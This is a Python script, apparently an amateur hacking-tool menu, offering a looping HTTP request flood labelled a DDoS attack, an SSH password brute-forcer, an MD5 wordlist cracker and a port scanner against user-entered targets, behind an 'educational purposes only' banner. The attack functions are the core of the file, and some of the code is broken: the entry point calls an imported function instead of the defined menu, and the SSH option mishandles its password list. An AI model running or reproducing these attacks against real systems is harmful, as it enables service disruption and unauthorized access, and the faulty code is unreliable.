from Fl0pp4 import main_menu
import pyfiglet
import requests
import time
import random
import string
import os
import subprocess
import socket
import hashlib
import base64
import paramiko

def print_intro():
    """Affiche l'intro ASCII art"""
    print("""
                                                                                                                                                                                
                                                                                                                                                                                
                                                                                                                                                                                
                                                                           MMWWWMM                                                                                              
                                                 MWWWWWWWWWWWWWWWWWWWWMWWMWWMMWMM                                                                                               
                                              MWWWWM          MWMWMMMMMMMM                                                                                                      
                                             WWMM           WWWW                                                                                                                
                                           MWW           MMWWW            MWWWW     MWMMWW MMM                                                   WWMM                           
                                           MMW          WWWWM            WWWWW    MWWWW     MM                                                 WWWWW                            
                                           MMM         WWWWW            WWWW     MWWM       WW                                              MMWWWW                              
                                            MWMMM    xWWWWW           MWWWW    WWWWM       MWM                                            MMWWWMM                               
                                                 WMMWMWWWMMMMWMMN    MWWM    MWWWWM       WWWM                                          WWWMWWWM                                
                                                   MWWWM   WWW     WWWWW    MWWWW        WWWW    NMMWMWMM        NWMMMWMMM           MMM MMWWW                                
                                                  MWWWW   MMW    MMWWWW    WWWWW        WWWMM  MWWWWMMMWWM      MWWWMMMMWMW       WMWM  MWWWM                                   
                                                 WWWWM    MM    MWWWWM    MWWWM        WWWWM  WWWWMW   MWM     WWWWM   WWWW    MMMMM   MWWWW                                    
                                               MWWWW           MWWWW    MWWWWM       KWWWMM  NWWWW    MWWW   MWWWM    MWWWW  MMMM     MWWW   MMM                                
                                              WWWWW           MWWMN    MMMWWM       MWWMW   MWWMM    WWWW  MWWWWW    MWWWM MWWMMMMMMWWWWWWWWMWM                                
                                            WWWWW            MWWM   MMMM MWM       WWWM   MMWWM    WWWWW MMMWWWW   MMWWWMMMM       MWWW                                         
                                          WWWWM             MWWX  MMMM   MWM     MWWM    MMWWM   WMWWWWMMMMWWWW   MWWWWMMMN       MWWMM                                         
                               MMM    MWWWWWM               MWMMMMMM     MWM  MMMWM     MWWWMM MMWWWMMM WWWWMMM WWWWWWM         MMWWMN                                          
                                MMMMMMWWM                    MWMM         MMMMMMM     MWWWW  MMWWM     MWWM  MMWWW             MMMMMMM                                          
                                                                                     WWWWM            WWWM                                                                     
                                                                                   MWWWM            MWWWM                                                                       
                                                                                  MMWWW           MWWWW                                                                         
                                                                                 MWWW            MWWWW                                                                          
                                                                               MWWWM            WWWWW                                                                           
                                                                              MMWWW           MMMWWM                                                           The tool is for educational purposes only. Do not use it for illegal activities.                                                             
                                                                                                                                                                                
                                                                               
                                                                                
                                                                                 [--] Made By Fl0pp4 [--]                                                                                                       
                                                                                                                                                                                
""")

def ddos_attack(url):
    while True:
        try:
            response = requests.get(url)
            print(f"Attacking {url} - Status Code: {response.status_code}")
        except requests.exceptions.RequestException as e:
            print(f"Error attacking {url}: {e}")
        time.sleep(0.1)  # Ajustez le délai selon vos besoins

def port_scanner(target, ports):
    print(f"Scanning {target} for open ports...")
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((target, port))
        if result == 0:
            print(f"Port {port} is open")
        sock.close()

def hash_cracker(hash_value, wordlist):
    with open(wordlist, 'r') as file:
        for line in file:
            word = line.strip()
            if hashlib.md5(word.encode()).hexdigest() == hash_value:
                print(f"Hash cracked: {word}")
                return
    print("Hash not found in wordlist")

def base64_encode(text):
    encoded_bytes = base64.b64encode(text.encode('utf-8'))
    encoded_str = encoded_bytes.decode('utf-8')
    print(f"Base64 encoded: {encoded_str}")

def base64_decode(encoded_text):
    decoded_bytes = base64.b64decode(encoded_text.encode('utf-8'))
    decoded_str = decoded_bytes.decode('utf-8')
    print(f"Base64 decoded: {decoded_str}")

def ssh_brute_force(target, username, password_list):
    for password in password_list:
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(target, username=username, password=password)
            print(f"SSH login successful with password: {password}")
            ssh.close()
            return
        except paramiko.AuthenticationException:
            print(f"SSH login failed with password: {password}")
        except paramiko.SSHException as sshException:
            print(f"Unable to establish SSH connection: {sshException}")
        except Exception as e:
            print(f"Exception in connecting: {e}")

def generate_random_string(length):
    letters = string.ascii_letters + string.digits
    return ''.join(random.choice(letters) for i in range(length))

def create_directory():
    dir_name = generate_random_string(10)
    os.makedirs(dir_name)
    print(f"Directory '{dir_name}' created")

def list_files():
    for root, dirs, files in os.walk('.'):
        for file in files:
            print(file)

def delete_file():
    file_name = input("Enter the file name to delete: ")
    if os.path.exists(file_name):
        os.remove(file_name)
        print(f"File '{file_name}' deleted")
    else:
        print(f"File '{file_name}' not found")

def main():
    print_intro()
    print("1. Attack DDOS")
    print("2. Port Scanner")
    print("3. Hash Cracker")
    print("4. Base64 Encode")
    print("5. Base64 Decode")
    print("6. Create Directory")
    print("7. List Files")
    print("8. Delete File")
    print("9. SSH Brute Force")
    print("10. Option 10")
    print("11. Option 11")
    print("12. Option 12")

    choice = input("Enter the number of the option you want: ")

    if choice == "1":
        url = input("Enter the URL to attack: ")
        ddos_attack(url)
    elif choice == "2":
        target = input("Enter the target IP: ")
        ports = list(map(int, input("Enter the ports to scan (comma-separated): ").split(',')))
        port_scanner(target, ports)
    elif choice == "3":
        hash_value = input("Enter the hash value: ")
        wordlist = input("Enter the path to the wordlist: ")
        hash_cracker(hash_value, wordlist)
    elif choice == "4":
        text = input("Enter the text to encode: ")
        base64_encode(text)
    elif choice == "5":
        encoded_text = input("Enter the encoded text: ")
        base64_decode(encoded_text)
    elif choice == "6":
        create_directory()
    elif choice == "7":
        list_files()
    elif choice == "8":
        delete_file()
    elif choice == "9":
        target = input("Enter the target IP: ")
        username = input("Enter the username: ")
        password_list = input("Enter the path to the password list: ").splitlines()
        ssh_brute_force(target, username, password_list)
    elif choice == "10":
        print("Option 10 selected")
        # Ajoutez le code pour l'option 10 ici
    elif choice == "11":
        print("Option 11 selected")
        # Ajoutez le code pour l'option 11 ici
    elif choice == "12":
        print("Option 12 selected")
        # Ajoutez le code pour l'option 12 ici
    else:
        print("Invalid option")

if __name__ == "__main__":
    main_menu()